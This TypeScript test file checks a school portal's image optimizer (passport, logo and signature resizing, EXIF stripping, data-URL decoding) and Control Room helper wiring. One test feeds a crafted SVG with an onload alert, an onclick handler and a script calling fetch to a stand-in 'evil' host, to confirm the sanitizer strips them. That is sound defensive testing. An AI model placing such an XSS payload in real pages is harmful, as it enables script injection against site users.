import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import sharp from "sharp";
import {
    extractAssetIdsFromTextOrUrl,
    worstProbeStatus,
} from "./control-room-health-utils";
import {
    decodeBase64ImageDataUrl,
    optimizeServerImage,
    sanitizeSvgBuffer,
} from "./server-image-optimizer";

test("optimizeServerImage shrinks oversized passport images to <= 480px JPEG compatible with React-PDF", async () => {
    // Generate a large 1600x1200 noisy PNG (larger uncompressed payload simulating phone/camera photo)
    const rawPng = await sharp({
        create: {
            width: 1600,
            height: 1200,
            channels: 4,
            background: { r: 24, g: 92, b: 185, alpha: 0.95 },
        },
    })
        .png()
        .toBuffer();

    const result = await optimizeServerImage(rawPng, "image/webp", "passport");
    assert.equal(result.ok, true);
    if (!result.ok) return;

    assert.equal(result.asset.mimeType, "image/jpeg");
    assert.equal(result.asset.extension, "jpg");
    assert.ok(result.asset.width <= 480);
    assert.ok(result.asset.height <= 480);

    const outMeta = await sharp(result.asset.buffer).metadata();
    assert.equal(outMeta.format, "jpeg");
    assert.ok(!outMeta.exif, "EXIF metadata must be stripped");
});

test("optimizeServerImage preserves alpha PNG for transparent logos/signatures and sanitizes SVG", async () => {
    const transparentLogo = await sharp({
        create: {
            width: 900,
            height: 900,
            channels: 4,
            background: { r: 12, g: 75, b: 140, alpha: 0 },
        },
    })
        .composite([
            {
                input: await sharp({
                    create: {
                        width: 400,
                        height: 400,
                        channels: 4,
                        background: { r: 220, g: 45, b: 60, alpha: 1 },
                    },
                })
                    .png()
                    .toBuffer(),
                top: 250,
                left: 250,
            },
        ])
        .png()
        .toBuffer();

    const logoRes = await optimizeServerImage(transparentLogo, "image/png", "logo");
    assert.equal(logoRes.ok, true);
    if (logoRes.ok) {
        assert.equal(logoRes.asset.mimeType, "image/png");
        assert.ok(logoRes.asset.width <= 512);
        assert.ok(logoRes.asset.height <= 512);
    }

    const sigRes = await optimizeServerImage(transparentLogo, "image/png", "signature");
    assert.equal(sigRes.ok, true);
    if (sigRes.ok) {
        assert.equal(sigRes.asset.mimeType, "image/png");
        assert.ok(sigRes.asset.width <= 480);
        assert.ok(sigRes.asset.height <= 180);
    }

    const dirtySvg = Buffer.from(
        `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>fetch('http://evil')</script><rect width="10" height="10" onclick="xss()" /></svg>`,
        "utf8"
    );
    const cleaned = sanitizeSvgBuffer(dirtySvg);
    assert.equal(cleaned.error, undefined);
    const svgText = cleaned.buffer.toString("utf8");
    assert.doesNotMatch(svgText, /<script|onload|onclick|javascript:/i);

    // SVG rejected for passport preset
    const svgPassport = await optimizeServerImage(dirtySvg, "image/svg+xml", "passport");
    assert.equal(svgPassport.ok, false);
});

test("decodeBase64ImageDataUrl parses valid payloads and rejects malformed inputs", () => {
    const sample = `data:image/jpg;base64,${Buffer.from("hello-img").toString("base64")}`;
    const decoded = decodeBase64ImageDataUrl(sample);
    assert.ok(decoded);
    assert.equal(decoded?.mimeType, "image/jpeg");
    assert.equal(decoded?.buffer.toString("utf8"), "hello-img");

    assert.equal(decodeBase64ImageDataUrl("https://example.com/a.png"), null);
    assert.equal(decodeBase64ImageDataUrl("data:image/png;base64,"), null);
});

test("Control Room diagnostic helpers extract referenced asset IDs and compute worst status", () => {
    assert.equal(worstProbeStatus(["HEALTHY", "HEALTHY"]), "HEALTHY");
    assert.equal(worstProbeStatus(["HEALTHY", "WARNING"]), "WARNING");
    assert.equal(worstProbeStatus(["WARNING", "CRITICAL"]), "CRITICAL");

    const ids = new Set<string>();
    extractAssetIdsFromTextOrUrl("/api/assets/logos/cm123_abc?exp=99", ids);
    extractAssetIdsFromTextOrUrl(
        '<p>Figure: <img src="https://school.schmgtportal.com/api/assets/files/cm999_xyz" /></p>',
        ids
    );
    assert.equal(ids.has("cm123_abc"), true);
    assert.equal(ids.has("cm999_xyz"), true);
    assert.equal(ids.size, 2);
});

test("Hybrid Image Optimization & Control Room Batch 1 wiring is consistent across Web and UniPort", () => {
    const root = path.resolve(process.cwd(), "../..");

    const nextConfig = fs.readFileSync(path.join(root, "apps/web/next.config.js"), "utf8");
    assert.match(nextConfig, /"sharp"/);

    const proxy = fs.readFileSync(path.join(root, "apps/web/proxy.ts"), "utf8");
    for (const p of ["/health", "/storage", "/security"]) {
        assert.equal(proxy.includes(`"${p}"`), true, `Missing ${p} in Control Room proxy`);
    }

    const sidebar = fs.readFileSync(path.join(root, "apps/web/components/sidebar.tsx"), "utf8");
    assert.match(sidebar, /href:\s*"\/health"/);
    assert.match(sidebar, /href:\s*"\/storage"/);
    assert.match(sidebar, /href:\s*"\/security"/);

    for (const uiPath of [
        "apps/web/app/(portal)/admin/settings/settings-form.tsx",
        "apps/web/app/(portal)/director/settings/settings-client.tsx",
        "apps/web/app/(portal)/admin/students/new/student-form.tsx",
        "apps/web/app/(portal)/admin/students/profile/[id]/profile-form.tsx",
        "apps/web/app/(portal)/class/students/[id]/edit/edit-form.tsx",
        "apps/web/app/(portal)/admin/management-comments/management-comments-section.tsx",
    ]) {
        const src = fs.readFileSync(path.join(root, uiPath), "utf8");
        assert.match(src, /optimizeClientImageFile/, `Expected optimizeClientImageFile in ${uiPath}`);
    }

    for (const uniPath of [
        "apps/uniport-app/src/components/admin/AdminBillsAnnouncementsSettings.tsx",
        "apps/uniport-app/src/components/director/DirectorOversightWorkspace.tsx",
        "apps/uniport-app/src/components/admin/AdminManagementCommentsSection.tsx",
    ]) {
        const src = fs.readFileSync(path.join(root, uniPath), "utf8");
        assert.match(src, /optimizeUniPortImageFile/, `Expected optimizeUniPortImageFile in ${uniPath}`);
    }
});

